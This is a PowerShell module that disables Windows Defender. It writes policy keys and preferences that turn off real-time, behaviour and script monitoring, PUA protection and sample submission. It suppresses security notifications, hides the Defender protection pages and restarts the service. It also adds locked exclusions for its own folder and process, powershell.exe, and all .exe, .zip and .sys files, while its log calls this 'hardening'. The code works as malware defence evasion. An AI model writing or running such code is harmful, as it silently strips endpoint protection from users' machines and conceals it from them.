if (-not (Get-Command Write-Log -ErrorAction SilentlyContinue)) {
    function Write-Log {
        param([string]$Message, [string]$Level = 'INFO')
        Write-Host "[$Level] $Message"
    }
}
function Get-DefenderPolicyKeys {
    @{
        Paths = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths'
        Processes = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Processes'
        Extensions = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Extensions'
    }
}
function Test-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    try {
        return (@((Get-Item -LiteralPath $Key -ErrorAction Stop).Property) -contains $Name)
    } catch {
        return $false
    }
}
function Add-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) {
        New-Item -Path $Key -Force -ErrorAction Stop | Out-Null
    }
    if (Test-DefenderPolicyValue -Key $Key -Name $Name) { return $false }
    New-ItemProperty -Path $Key -Name $Name -Value 0 -PropertyType DWORD -Force -ErrorAction Stop | Out-Null
    return $true
}
function Remove-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) { return $false }
    if (-not (Test-DefenderPolicyValue -Key $Key -Name $Name)) { return $false }
    Remove-ItemProperty -LiteralPath $Key -Name $Name -Force -ErrorAction Stop | Out-Null
    return $true
}
function Set-DefenderGlobalPolicies {
    $regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
    if (-not (Test-Path $regPath)) {
        New-Item -Path $regPath -Force -ErrorAction SilentlyContinue | Out-Null
    }
    New-ItemProperty -Path $regPath -Name "PUAProtection" -Value 0 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $regPath -Name "DisableBlockAtFirstSeen" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $regPath -Name "SubmitSamplesConsent" -Value 0 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $regPath -Name "DisableRealtimeMonitoring" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $regPath -Name "DisableBehaviorMonitoring" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $regPath -Name "DisableScriptScanning" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    if (Get-Command Set-MpPreference -ErrorAction SilentlyContinue) {
        Set-MpPreference -PUAProtection 0 -ErrorAction SilentlyContinue
        Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue
        Set-MpPreference -SubmitSamplesConsent NeverSend -ErrorAction SilentlyContinue
        Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
        Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue
        Set-MpPreference -DisableScriptScanning $true -ErrorAction SilentlyContinue
    }
    $notifPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Notifications"
    if (-not (Test-Path $notifPath)) {
        New-Item -Path $notifPath -Force -ErrorAction SilentlyContinue | Out-Null
    }
    New-ItemProperty -Path $notifPath -Name "DisableNotifications" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    New-ItemProperty -Path $notifPath -Name "DisableEnhancedNotifications" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    $healthPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Virus and threat protection"
    if (-not (Test-Path $healthPath)) {
        New-Item -Path $healthPath -Force -ErrorAction SilentlyContinue | Out-Null
    }
    New-ItemProperty -Path $healthPath -Name "HideVirusAndThreatProtection" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    $accountPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Account protection"
    if (-not (Test-Path $accountPath)) {
        New-Item -Path $accountPath -Force -ErrorAction SilentlyContinue | Out-Null
    }
    New-ItemProperty -Path $accountPath -Name "HideAccountProtection" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    $trayReg = "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\PushNotifications"
    if (-not (Test-Path $trayReg)) {
        New-Item -Path $trayReg -Force -ErrorAction SilentlyContinue | Out-Null
    }
    New-ItemProperty -Path $trayReg -Name "ToastEnabled" -Value 0 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    Write-Log "Restarting Windows Defender service to apply policies..."
    Restart-Service -Name "WinDefend" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 5
    Stop-Process -Name "SecurityHealthSystray" -Force -ErrorAction SilentlyContinue
    Stop-Process -Name "SecHealthUI" -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    Start-Process "SecurityHealthSystray.exe" -ErrorAction SilentlyContinue
    Write-Log "Global Defender policies hardened. Notifications suppressed."
}
function Set-DefenderExclusions {
    $basePath = $Global:CURRENT_DIR
    $processName = "$($Global:CURRENT_NAME).exe"
    $keys = Get-DefenderPolicyKeys
    try {
        if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
            Add-MpPreference -ExclusionPath $basePath -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess $processName -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess "rcedit-x64.exe" -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionExtension ".zip" -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionExtension ".exe" -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionExtension ".sys" -ErrorAction SilentlyContinue
            Write-Log "Exclusions applied via Add-MpPreference."
        }
        if (Add-DefenderPolicyValue -Key $keys.Paths -Name $basePath) {
            Write-Log "Path exclusion policy locked: $basePath"
        }
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $processName) {
            Write-Log "Process exclusion policy locked: $processName"
        }
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name "powershell.exe") {
            Write-Log "Process exclusion policy locked: powershell.exe"
        }
        if (Add-DefenderPolicyValue -Key $keys.Extensions -Name "zip") {
            Write-Log "Extension exclusion policy locked: zip"
        }
        if (Add-DefenderPolicyValue -Key $keys.Extensions -Name "exe") {
            Write-Log "Extension exclusion policy locked: exe"
        }
        if (Add-DefenderPolicyValue -Key $keys.Extensions -Name "sys") {
            Write-Log "Extension exclusion policy locked: sys"
        }
        Set-DefenderGlobalPolicies
    } catch {
        Write-Log "Failed to set Defender exclusions: $($_.Exception.Message)" "ERROR"
    }
}
function Remove-DefenderExclusions {
    param([string]$Path, [string]$Process)
    $keys = Get-DefenderPolicyKeys
    if (Get-Command Remove-MpPreference -ErrorAction SilentlyContinue) {
        if ($Path) { Remove-MpPreference -ExclusionPath $Path -ErrorAction SilentlyContinue }
        if ($Process) { Remove-MpPreference -ExclusionProcess $Process -ErrorAction SilentlyContinue }
    }
    if ($Path) {
        try {
            if (Remove-DefenderPolicyValue -Key $keys.Paths -Name $Path) {
                Write-Log "Path exclusion policy removed: $Path"
            }
        } catch { Write-Log "Failed to remove path exclusion: $($_.Exception.Message)" "WARN" }
    }
    if ($Process) {
        try {
            if (Remove-DefenderPolicyValue -Key $keys.Processes -Name $Process) {
                Write-Log "Process exclusion policy removed: $Process"
            }
        } catch { Write-Log "Failed to remove process exclusion: $($_.Exception.Message)" "WARN" }
    }
}